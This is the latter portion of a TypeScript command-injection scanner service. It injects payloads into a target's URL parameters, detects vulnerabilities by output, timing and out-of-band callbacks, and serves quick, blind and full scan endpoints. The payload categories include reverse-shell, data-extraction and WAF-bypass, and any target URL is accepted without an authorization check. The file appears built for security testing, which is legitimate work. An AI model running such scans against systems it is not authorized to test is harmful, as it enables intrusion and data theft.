        for (const payload of payloadsToTest) {
          const result = await this.executeCMDITest(
            request.target,
            param.name,
            param.value,
            payload,
            request.method || 'GET',
            request.headers,
            baseline,
            request.oobCallbackUrl
          );
          
          testResults.push(result);

          if (result.isVulnerable && result.confidence >= 0.45) {
            vulnerabilities.push({
              id: `cmdi-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`,
              type: 'command_injection',
              subtype: `${payload.category}/${payload.subcategory}`,
              parameter: param.name,
              payload: payload.payload,
              evidence: result.evidence,
              confidence: result.confidence,
              severity: payload.severity,
              platform: result.detectedPlatform || (Array.isArray(payload.platform) ? payload.platform[0] : undefined),
              commandExecuted: payload.command,
              remediation: this.getRemediation(payload.category),
              requestUrl: result.url,
              responseSnippet: result.bodySnippet?.substring(0, 600) || '',
              responseTimeMs: result.responseTimeMs,
              detectionMethod: result.detectionMethod,
              timestamp: new Date().toISOString()
            });
          }

          // Small delay between requests
          await new Promise(resolve => setTimeout(resolve, 30));
        }
      }

      // Build final result
      const scanResult: ScanResult = {
        success: true,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration: Date.now() - startTime,
        vulnerabilities,
        summary: this.calculateSummary(vulnerabilities),
        scannedParameters: testParams.length,
        testedPayloads: testResults.length,
        detectedPlatform: baseline.platformHint || 'unknown',
        baselineResponseTime: baseline.responseTimeMs,
        testResults: testResults.filter(r => r.isVulnerable || r.error) // Keep interesting results
      };

      console.log(`[CMDi Scanner] Scan complete: ${vulnerabilities.length} vulnerabilities found`);
      
      return scanResult;

    } catch (error) {
      console.error(`[CMDi Scanner] Scan error:`, error);
      return {
        success: false,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration: Date.now() - startTime,
        vulnerabilities: [],
        summary: { totalVulns: 0, critical: 0, high: 0, medium: 0, low: 0, info: 0 },
        scannedParameters: 0,
        testedPayloads: 0,
        detectedPlatform: 'unknown',
        baselineResponseTime: 0,
        testResults: [],
        error: error instanceof Error ? error.message : 'Unknown error'
      };
    }
  }

  /**
   * Extract parameters from URL
   */
  private extractParameters(url: URL, customParams?: Record<string, string>): Array<{ name: string; value: string }> {
    const params: Array<{ name: string; value: string }> = [];
    
    url.searchParams.forEach((value, name) => {
      params.push({ name, value });
    });
    
    if (customParams) {
      Object.entries(customParams).forEach(([name, value]) => {
        params.push({ name, value: String(value) });
      });
    }
    
    return params;
  }

  /**
   * Calculate summary statistics
   */
  private calculateSummary(vulnerabilities: Vulnerability[]): ScanResult['summary'] {
    return {
      totalVulns: vulnerabilities.length,
      critical: vulnerabilities.filter(v => v.severity === 'critical').length,
      high: vulnerabilities.filter(v => v.severity === 'high').length,
      medium: vulnerabilities.filter(v => v.severity === 'medium').length,
      low: vulnerabilities.filter(v => v.severity === 'low').length,
      info: vulnerabilities.filter(v => v.severity === 'info').length
    };
  }

  /**
   * Get remediation advice
   */
  private getRemediation(category: string): string {
    const remediations: Record<string, string> = {
      'separator': 'Never pass unsanitized user input to shell commands. Use parameterized APIs, allowlists, or language-native process spawning functions.',
      'pipe': 'Avoid shell interpretation of pipes. Use proper argument passing. Validate and sanitize all input before use in any command context.',
      'and-operator': 'Sanitize all input before use in command construction. Implement strict allowlists for acceptable values. Escape special characters properly.',
      'or-operator': 'Implement strict input validation and sanitization. Never concatenate user input directly into command strings.',
      'newline': 'Strip or encode newline characters (%0a, %0d, \\r, \\n) from all user input. Use safe APIs that don\'t invoke shells.',
      'backtick': 'Disable backtick/command substitution in application context. Filter backtick characters from user input.',
      'substitution': 'Avoid eval(), exec(), system() calls with user input. Use parameterized alternatives. Filter $() and ${} sequences.',
      'time-based': 'Monitor response times for anomalies. Implement strict timeouts on all operations. Consider rate limiting.',
      'oob': 'Block outbound connections to untrusted destinations. Monitor network traffic for unusual DNS lookups or HTTP requests. Use egress filtering.',
      'windows': 'Apply same security principles on Windows. Use ProcessStartInfo with proper argument handling. Avoid cmd.exe invocation with user input.',
      'encoded': 'Decode and validate input at each processing step. Apply consistent character encoding. Normalize before validation.',
      'header-based': 'Do not trust or use header values (User-Agent, Referer, Cookie, etc.) in command contexts. Sanitize all header values.',
      'linux-specific': 'Run applications with minimal privileges using principle of least privilege. Use containerization for isolation.',
      'data-extraction': 'Implement access controls on sensitive files. Run applications as non-root user. Restrict filesystem access.',
      'reverse-shell': 'Block outbound connections to non-standard ports. Monitor for suspicious process creation. Use network segmentation.',
      'bypass': 'Implement defense-in-depth: input validation, output encoding, least privilege, WAF rules, runtime protection (RASP).'
    };
    
    return remediations[category] || 'Never pass unsanitized user input to system commands. Use safe alternatives like language-native APIs with proper parameter handling.';
  }

  /**
   * Get payload statistics
   */
  getPayloadStats(): { total: number; byCategory: Record<string, number>; byPlatform: Record<string, number>; bySeverity: Record<string, number> } {
    const byCategory: Record<string, number> = {};
    const byPlatform: Record<string, number> = {};
    const bySeverity: Record<string, number> = {};
    
    for (const payload of CMD_PAYLOADS) {
      byCategory[payload.category] = (byCategory[payload.category] || 0) + 1;
      bySeverity[payload.severity] = (bySeverity[payload.severity] || 0) + 1;
      
      for (const plat of payload.platform) {
        byPlatform[plat] = (byPlatform[plat] || 0) + 1;
      }
    }
    
    return { total: CMD_PAYLOADS.length, byCategory, byPlatform, bySeverity };
  }

  /**
   * Get available scan types
   */
  getScanTypes(): string[] {
    return [...new Set(CMD_PAYLOADS.map(p => p.category))];
  }
}

// ============================================================================
// HTTP API Server
// ============================================================================

const scanner = new CMDInjectionScanner();

console.log('[Command Injection Scanner] Starting server on port 3043...');
console.log(`[Command Injection Scanner] Total payloads loaded: ${scanner.getPayloadStats().total}`);
console.log(`[Command Injection Scanner] Categories: ${scanner.getScanTypes().join(', ')}`);

serve({
  port: 3043,
  fetch(req: Request): Response {
    const url = new URL(req.url);
    
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
      'Content-Type': 'application/json'
    };

    if (req.method === 'OPTIONS') {
      return new Response(null, { status: 204, headers: corsHeaders });
    }

    // Health check endpoint
    if (url.pathname === '/health') {
      return Response.json({
        status: 'ok',
        service: 'cmdi-scanner',
        version: '2.0.0-production',
        mode: 'production',
        features: [
          'real-http-requests',
          'timing-analysis',
          'platform-detection',
          'oob-detection',
          'output-pattern-matching',
          'error-analysis',
          'waf-bypass-payloads'
        ],
        payloadCount: scanner.getPayloadStats().total,
        timestamp: new Date().toISOString()
      }, { headers: corsHeaders });
    }

    // Payload statistics
    if (url.pathname === '/api/stats') {
      return Response.json({
        success: true,
        data: scanner.getPayloadStats()
      }, { headers: corsHeaders });
    }

    // Available scan types
    if (url.pathname === '/api/types') {
      return Response.json({
        success: true,
        data: scanner.getScanTypes()
      }, { headers: corsHeaders });
    }

    // Main scan endpoint
    if (url.pathname === '/api/scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        console.log(`[CMDi Scanner] Starting production scan: ${body.target}`);
        
        const result = await scanner.scan(body);
        
        console.log(`[CMDi Scanner] Scan complete: ${result.vulnerabilities.length} vulnerabilities found`);
        
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    // Quick scan - focus on high-confidence, non-blind payloads
    if (url.pathname === '/api/quick-scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        // Focus on direct output-based detection
        body.scanTypes = ['separator', 'pipe', 'and-operator', 'or-operator', 'backtick', 'substitution'];
        
        const result = await scanner.scan(body);
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    // Blind scan - focus on time-based detection
    if (url.pathname === '/api/blind-scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        // Focus on time-based payloads
        body.scanTypes = ['time-based'];
        body.timeout = 35000; // Longer timeout for timing tests
        
        const result = await scanner.scan(body);
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    // Full scan - everything including OOB
    if (url.pathname === '/api/full-scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        // Test all categories
        delete body.scanTypes;
        body.timeout = 45000; // Extended timeout
        
        const result = await scanner.scan(body);
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    return Response.json({
      success: false,
      error: 'Endpoint not found',
      availableEndpoints: ['/health', '/api/stats', '/api/types', '/api/scan', '/api/quick-scan', '/api/blind-scan', '/api/full-scan']
    }, { status: 404, headers: corsHeaders });
  }
});

console.log('[Command Injection Scanner] Server ready at http://localhost:3043');
console.log('[Command Injection Scanner] Production mode enabled with real HTTP testing and timing analysis');
